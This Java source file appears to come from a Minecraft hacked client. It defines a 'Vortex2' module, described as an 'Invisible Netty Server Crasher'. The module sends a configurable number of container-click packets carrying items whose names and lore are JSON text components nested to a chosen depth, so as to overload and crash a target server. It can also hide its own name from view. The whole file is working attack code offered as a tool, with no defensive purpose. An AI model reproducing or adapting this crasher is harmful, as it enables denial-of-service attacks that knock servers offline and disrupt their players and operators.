package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Optional;
import net.minecraft.nbt.CompoundTag;
import net.minecraft.nbt.ListTag;
import net.minecraft.nbt.StringTag;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.item.Items;
import us.whitedev.crashers.Crasher;
import us.whitedev.gui.clickgui.ClickGui;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataCustomName;
import us.whitedev.protocol.components.data.impl.DataLore;
import us.whitedev.protocol.components.objects.ItemStack;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketContainerClick;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

public class Vortex2
implements Crasher {
    private static final String METHOD_NAME = "Vortex2";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int power = Integer.parseInt(args[3]);
        String type = args[4].toLowerCase(Locale.ROOT);
        this.setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + (ClickGui.IS_VISIBLE ? this.getName() : "******"), true);
        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            Int2ObjectOpenHashMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<ItemStack>();
            ItemStack itemStack = new ItemStack(1, 1, this.getDataComponents(type, power));
            PacketCodec.sendPacket(new PacketContainerClick(protocol, 0, 1, 10, PacketContainerClick.ContainerActionType.CLICK_ITEM, PacketContainerClick.ContainerAction.RIGHT_CLICK, itemStack, itemMap), packets);
        } else {
            Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack> itemMap = new Int2ObjectOpenHashMap<net.minecraft.world.item.ItemStack>();
            net.minecraft.world.item.ItemStack itemStack = new net.minecraft.world.item.ItemStack(Items.CHERRY_CHEST_BOAT, 1, Optional.of(this.getNBTComponents(type, power)));
            PacketHelper.send(new ServerboundContainerClickPacket(0, 0, 1, 1, ClickType.PICKUP, itemStack, itemMap));
        }
        this.setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private DataComponents getDataComponents(String type, int power) {
        String dotExtra = "{" + "\"extra\":[{".repeat(power) + "\"text\":\".\"}],".repeat(power) + "\"text\":\".\"}";
        String keyBindExtra = "{" + "\"extra\":[{".repeat(power) + "\"keybind\":\"\"}],".repeat(power) + "\"keybind\":\"\"}";
        DataComponents components = new DataComponents();
        ArrayList<CompoundTag> itemLore = new ArrayList<CompoundTag>();
        switch (type) {
            case "default": {
                CompoundTag keyBindComp = bypassHelper.convert(keyBindExtra);
                itemLore.add(keyBindComp);
                DataCustomName dataCustomName = new DataCustomName(keyBindComp);
                DataLore dataLore = new DataLore(itemLore);
                components.put(dataCustomName);
                components.put(dataLore);
                break;
            }
            case "boost": {
                CompoundTag dotExtraComp = bypassHelper.convert(dotExtra);
                for (int i = 0; i < 4; ++i) {
                    itemLore.add(dotExtraComp);
                }
                DataCustomName dataCustomName = new DataCustomName(dotExtraComp);
                DataLore dataLore = new DataLore(itemLore);
                components.put(dataCustomName);
                components.put(dataLore);
            }
        }
        return components;
    }

    private CompoundTag getNBTComponents(String type, int power) {
        String dotExtra = "{" + "\"extra\":[{".repeat(power) + "\"text\":\".\"}],".repeat(power) + "\"text\":\".\"}";
        String keyBindExtra = "{" + "\"extra\":[{".repeat(power) + "\"keybind\":\"\"}],".repeat(power) + "\"keybind\":\"\"}";
        CompoundTag display = new CompoundTag();
        CompoundTag comp = new CompoundTag();
        ListTag lore = new ListTag();
        switch (type) {
            case "default": {
                StringTag loreLine = new StringTag(keyBindExtra);
                lore.add(loreLine);
                display.put("Name", new StringTag(keyBindExtra));
                display.put("Lore", lore);
                comp.put("display", display);
                break;
            }
            case "boost": {
                StringTag loreLine = new StringTag(dotExtra);
                for (int i = 0; i < 4; ++i) {
                    lore.add(loreLine);
                }
                display.put("Name", new StringTag(dotExtra));
                display.put("Lore", lore);
                comp.put("display", display);
            }
        }
        return comp;
    }

    @Override
    public String getName() {
        return METHOD_NAME;
    }

    @Override
    public boolean getEnabled() {
        return this.enabled;
    }

    @Override
    public void setEnabled(boolean bool) {
        this.enabled = bool;
    }

    @Override
    public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Power", OptionType.INTEGER), new OptionUtil("Type", OptionType.LIST, new String[]{"Default", "Boost"}));
    }

    @Override
    public String getArgsUsage() {
        return "packets[100], power[10], type[default]";
    }

    @Override
    public String getDescription() {
        return "Invisible Netty Server Crasher";
    }
}
